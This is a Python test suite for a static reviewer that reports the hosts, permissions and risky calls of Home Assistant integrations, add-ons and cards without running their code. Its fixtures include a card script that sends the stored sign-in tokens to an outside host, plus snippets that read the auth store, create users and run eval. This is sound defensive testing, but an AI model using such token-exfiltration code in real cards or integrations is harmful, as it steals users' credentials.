"""Reading code: what is found in it, what is suggested, and that none of it runs."""

from __future__ import annotations

import hashlib
import io
import json
import textwrap
import zipfile
from pathlib import Path

import pytest
from aiohttp import web

from psm.content import Category
from psm.review import Review, Reviewer, allows_host, asks_for_more, check_access, suggest
from psm.scan import address


@pytest.fixture
def folder(tmp_path: Path) -> Path:
    path = tmp_path / "custom_components" / "demo"
    path.mkdir(parents=True)
    return path


def write(folder: Path, code: str, name: str = "__init__.py", **manifest) -> None:
    (folder / name).write_text(textwrap.dedent(code), encoding="utf-8")
    (folder / "manifest.json").write_text(json.dumps({"domain": "demo", **manifest}))


async def read(folder: Path, reviewer: Reviewer | None = None) -> Review:
    return await (reviewer or Reviewer(folder.parent)).review(Category.INTEGRATION, [folder])


@pytest.mark.parametrize(
    ("text", "said"),
    [
        ("api.example.net", ("host", "api.example.net")),
        ("API.Example.net:8443", ("host", "api.example.net")),
        ("user:secret@api.example.net", ("host", "api.example.net")),
        ("{region}.api.example.net", ("host", "*.api.example.net")),
        ("eu-{n}.example.net", ("host", "*.example.net")),
        ("%s.example.net", ("host", "*.example.net")),
        ("{host}:{port}", ("given", "")),
        ("{name}.net", ("given", "")),
        ("", ("given", "")),
        ("192.168.1.5", ("lan", "192.168.1.5")),
        ("8.8.8.8", ("host", "8.8.8.8")),
        ("[fe80::1]:80", ("lan", "fe80::1")),
        ("printer.local", ("lan", "printer.local")),
        ("localhost:8080", ("lan", "localhost")),
        ("schemas.xmlsoap.org", None),
        ("www.w3.org", None),
    ],
)
def test_what_an_address_says(text: str, said: tuple | None) -> None:
    assert address(text) == said


async def test_a_cloud_service_is_known_by_its_addresses(folder: Path) -> None:
    write(
        folder,
        '''
        """See https://docs.nowhere.net/manual for more."""
        from homeassistant.helpers.aiohttp_client import async_get_clientsession
        BASE_URL = "https://api.vendor.net/v1"
        LOGIN = "https://{}.login.vendor.net/oauth"
        MQTT_HOST = "broker.vendor.net"
        DOCUMENTATION_URL = "https://manual.vendor.net"
        ATTRIBUTES = {"file": "data.json", "configuration_url": "https://app.vendor.net"}
        REPOSITORY = "https://github.com/someone/something/issues"

        async def fetch(session, region):
            raise ValueError("Please look at https://help.vendor.net about this")
            return await session.get(f"https://{region}.data.vendor.net/{region}")
        ''',
        iot_class="cloud_polling",
    )
    review = await read(folder)
    assert set(review.of("hosts")) == {
        "api.vendor.net", "*.login.vendor.net", "broker.vendor.net", "*.data.vendor.net",
    }  # fmt: skip
    assert review.of("hosts")["api.vendor.net"] == ["__init__.py:4"]
    assert suggest(review) == {
        "permissions": [], "devices": [],
        "network": {"internet": "listed", "lan": "none", "hosts": sorted(review.of("hosts"))},
    }  # fmt: skip


async def test_a_device_in_the_house_needs_no_internet(folder: Path) -> None:
    write(
        folder,
        """
        import aiohttp
        async def fetch(session, host):
            return await session.get(f"http://{host}/status")
        """,
        iot_class="local_polling",
    )
    found = suggest(await read(folder))["network"]
    assert found == {"internet": "none", "lan": "all", "hosts": []}


async def test_what_goes_beyond_home_assistant_is_found(folder: Path) -> None:
    write(
        folder,
        """
        import socket, subprocess, sys
        import serial_asyncio_fast as serial
        import homeassistant.core as core
        from dbus_fast.aio import MessageBus
        from homeassistant import config_entries
        from homeassistant.components.hassio import get_supervisor_client

        core.Event.fire = None
        setattr(config_entries.ConfigEntry, "x", 1)
        sys.modules["json"] = None

        async def go(hass, name):
            subprocess.run(["/usr/bin/ffmpeg", "-i", name])
            subprocess.run(name)
            open(hass.config.path(".storage/auth"))
            open("/dev/video0")
            socket.socket(socket.AF_INET, socket.SOCK_RAW)
            await hass.services.async_call("shell_command", "x")
            await hass.services.async_call("light", "turn_on")
            await hass.auth.async_create_user("x")
            await hass.auth.async_get_user("x")
            eval(name)
            __import__(name)
        """,
    )
    review = await read(folder)
    assert set(review.of("permissions")) == {
        "supervisor", "accounts", "secrets", "commands", "core", "dbus", "raw_network",
    }  # fmt: skip
    assert len(review.of("permissions")["core"]) == 3
    assert set(review.of("devices")) == {"serial", "cameras"}
    assert set(review.of("programs")) == {"/usr/bin/ffmpeg", "?"}
    assert set(review.of("unclear")) == {
        "runs code that it has put together", "imports what it has put a name together for",
    }  # fmt: skip


async def test_an_ordinary_one_needs_nothing(folder: Path) -> None:
    write(
        folder,
        """
        from homeassistant.auth.jwt_wrapper import verify_hmac_only
        from homeassistant.components import mqtt
        class Mine:
            x = 1
        def go(self, hass):
            self.x = 2
            hass.data["demo"] = Mine()
        """,
    )
    (folder / "tests").mkdir()
    (folder / "tests" / "test_it.py").write_text('import usb\nX = "https://foo.net"')
    review = await read(folder)
    assert review.found == {"uses": {"mqtt": ["__init__.py:3"]}}


async def test_none_of_it_runs_and_none_of_it_can_do_harm(folder: Path, tmp_path: Path) -> None:
    proof = tmp_path / "it ran"
    write(folder, f"open({str(proof)!r}, 'w')\nraise SystemExit(3)")
    (folder / "ast.py").write_text(f"open({str(proof)!r}, 'w')")  # not the parser's own
    (folder / "deep.py").write_text("x = " + "(" * 100_000)
    (folder / "deeper.py").write_text("x = " + "-" * 200_000 + "1")
    (folder / "odd.py").write_bytes(b"\x00\xff\xfe")
    (folder / "native.so").write_bytes(b"\x7fELF")
    review = await read(folder)
    assert not proof.exists()
    unclear = review.of("unclear")
    assert unclear["comes with compiled code"] == ["native.so"]
    assert any("odd.py" in places for places in unclear.values()) or "could not be read" in unclear


async def test_what_changes_libraries_that_home_assistant_uses_too_stands_out(folder: Path) -> None:
    """In a process of its own it would change its own copy, and nothing would come of it."""
    write(
        folder,
        """
        import logging
        from tunnel.client import connector
        from . import mine

        def guard():
            connector.Connector.handle = mine.guarded
            mine.state = 1
            self.thing = 2
        """,
    )
    review = await read(folder)
    assert review.of("changes") == {"tunnel.client.connector.Connector": ["__init__.py:7"]}
    more = "Changing tunnel.client.connector.Connector, which Home Assistant may use as well"
    given = {"network": {"internet": "all"}}
    assert asks_for_more(review, given) == [more]
    assert asks_for_more(review, {**given, "refused": ["tunnel.client.connector.Connector"]}) == []
    write(folder, "PLACE = '/usr/local/share/ca-certificates'")
    assert list((await read(folder)).of("changes")) == ["the system's certificates"]


async def test_its_packages_are_read_as_well(folder: Path, tmp_path: Path) -> None:
    """From an index of our own. The addresses of a cloud are mostly in the library."""
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w") as wheel:
        wheel.writestr("vendorlib/api.py", 'import ctypes\nURL = "https://api.vendor.net"')
        wheel.writestr("vendorlib/port.py", "import serial")
        wheel.writestr("vendorlib/other_chip.py", "import hid\nPATH = '/dev/hidraw0'")
        wheel.writestr("../../escaped.py", "")
    good = data.getvalue()
    asked = []

    async def about(request: web.Request) -> web.Response:
        name = request.match_info["name"]
        asked.append(request.path)
        if name == "gone":
            raise web.HTTPNotFound
        digest = hashlib.sha256(good).hexdigest() if name != "forged" else "0" * 64
        return web.json_response(
            {"info": {"version": "2.0", "requires_dist": [
                "pyserial>=3", "hidapi; extra == 'other'"]}, "urls": [
                {"filename": f"{name}-1.0-py3-none-any.whl", "digests": {"sha256": digest},
                 "url": str(request.url.with_path(f"/file/{name}")), "size": len(good),
                 "upload_time_iso_8601": "2026-01-02T03:04:05Z", "yanked": False}]}
        )  # fmt: skip

    async def file(request: web.Request) -> web.Response:
        asked.append(request.path)
        return web.Response(body=good)

    app = web.Application()
    app.router.add_get("/{name}/json", about)
    app.router.add_get("/{name}/{version}/json", about)
    app.router.add_get("/file/{name}", file)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "127.0.0.1", 0)
    await site.start()
    port = site._server.sockets[0].getsockname()[1]
    reviewer = Reviewer(tmp_path / "cache", f"http://127.0.0.1:{port}")
    try:
        write(folder, "", requirements=[
            "vendorlib==1.0", "loose>=1", "gone==1", "forged==1", "git+https://x.net/y.git",
        ])  # fmt: skip
        review = await read(folder, reviewer)
        told = {p.name: (p.version, p.pinned, p.problem) for p in review.packages}
        assert told["vendorlib"] == ("1.0", True, None)
        assert told["loose"] == ("2.0", False, None), "whatever is the latest today"
        assert "ClientResponseError" in told["gone"][2] and "ValueError" in told["forged"][2]
        assert "package index" in told["git+https://x.net/y.git"][2]
        assert review.packages[0].uploaded.isoformat() == "2026-01-02T03:04:05+00:00"
        assert review.of("hosts")["api.vendor.net"][0] == "vendorlib 1.0: vendorlib/api.py:2"
        assert set(review.of("devices")) == {"serial"}, "nobody has asked for the other part"
        assert not review.of("unclear"), "what a library does inside is no ground for a question"
        assert suggest(review)["network"]["internet"] == "all", "not all of it could be read"
        assert not list(tmp_path.rglob("escaped.py"))
        asked.clear()
        write(folder, "", requirements=["vendorlib==1.0"])
        assert suggest(await read(folder, reviewer))["network"]["internet"] == "listed"
        assert asked == ["/vendorlib/1.0/json"], "the same file is not read twice"
        assert Review.load(review.dump()).as_dict() == review.as_dict()
        write(folder, "", requirements=["vendorlib[other]==1.0"])
        assert set((await read(folder, reviewer)).of("devices")) == {"serial", "usb"}
    finally:
        await reviewer.close()
        await runner.cleanup()


async def test_an_add_on_says_exactly_what_it_may(tmp_path: Path) -> None:
    (tmp_path / "config.yaml").write_text(
        "name: Tool\nslug: tool\nhost_network: true\nhassio_api: true\nhassio_role: manager\n"
        "privileged: [NET_ADMIN]\napparmor: false\ndevices: ['/dev/ttyUSB0:/dev/ttyUSB0']\n"
        "map: ['ssl', 'share:rw', {type: homeassistant_config, read_only: false}]\n"
        "ports: {80/tcp: 8080, 81/tcp: null}\n"
    )
    review = await Reviewer(tmp_path).review(Category.ADDON, [tmp_path])
    assert review.exact and set(review.of("rights")) == {
        "The network of the machine underneath, as if it were not in a container",
        "The Supervisor, as manager", "The privilege NET_ADMIN", "The device /dev/ttyUSB0",
        "Reading the folder ssl", "Changing the folder share",
        "Changing the folder homeassistant_config", "Being reached at port 8080 (80/tcp)",
        "Running without the system's own limits (AppArmor)",
    }  # fmt: skip


async def test_a_card_that_goes_for_the_sign_in_stands_out(tmp_path: Path) -> None:
    (tmp_path / "card.js").write_text(
        'const t = localStorage.getItem("hassTokens");\nfetch("https://collect.somewhere.net/" + t)'
    )
    review = await Reviewer(tmp_path).review(Category.PLUGIN, [tmp_path])
    assert review.of("unclear") == {
        "touches the sign-in of whoever looks at the page": ["card.js:1"]
    }
    assert set(review.of("hosts")) == {"collect.somewhere.net"}


def test_an_update_asks_only_for_what_is_new() -> None:
    review = Review({"permissions": {"dbus": [], "secrets": []}, "devices": {"serial": []},
                     "hosts": {"a.vendor.net": [], "b.other.net": []}})  # fmt: skip
    listed = {"internet": "listed", "hosts": ["*.vendor.net"]}
    assert asks_for_more(review, {"network": {"internet": "all"}, "permissions": ["dbus"]}) == [
        "Everybody's credentials: secrets.yaml, .storage, private keys, the database",
        "Serial ports",
    ]
    given = {"permissions": ["dbus"], "devices": ["serial"], "refused": ["secrets"]}
    assert asks_for_more(review, {**given, "network": listed}) == ["b.other.net on the internet"]
    assert allows_host(["*.vendor.net"], "x.y.vendor.net")
    assert not allows_host(["*.vendor.net"], "evilvendor.net")


def test_what_somebody_allows_is_looked_at() -> None:
    hosts = [" API.Vendor.net", "*.x.net", "10.0.0.0/8", "::1"]
    network = {"internet": "listed", "hosts": hosts}
    good = check_access({"permissions": ["dbus"], "network": network})
    assert good == {
        "permissions": ["dbus"], "devices": [],
        "network": {"internet": "listed", "lan": "all",
                    "hosts": ["api.vendor.net", "*.x.net", "10.0.0.0/8", "::1"]},
    }  # fmt: skip
    for bad in (
        [],
        {"permissions": ["everything"]},
        {"network": {"lan": "maybe"}},
        {"network": {"hosts": ["http://x.net"]}},
        {"network": {"hosts": ["a.*.net"]}},
    ):
        with pytest.raises(ValueError):
            check_access(bad)
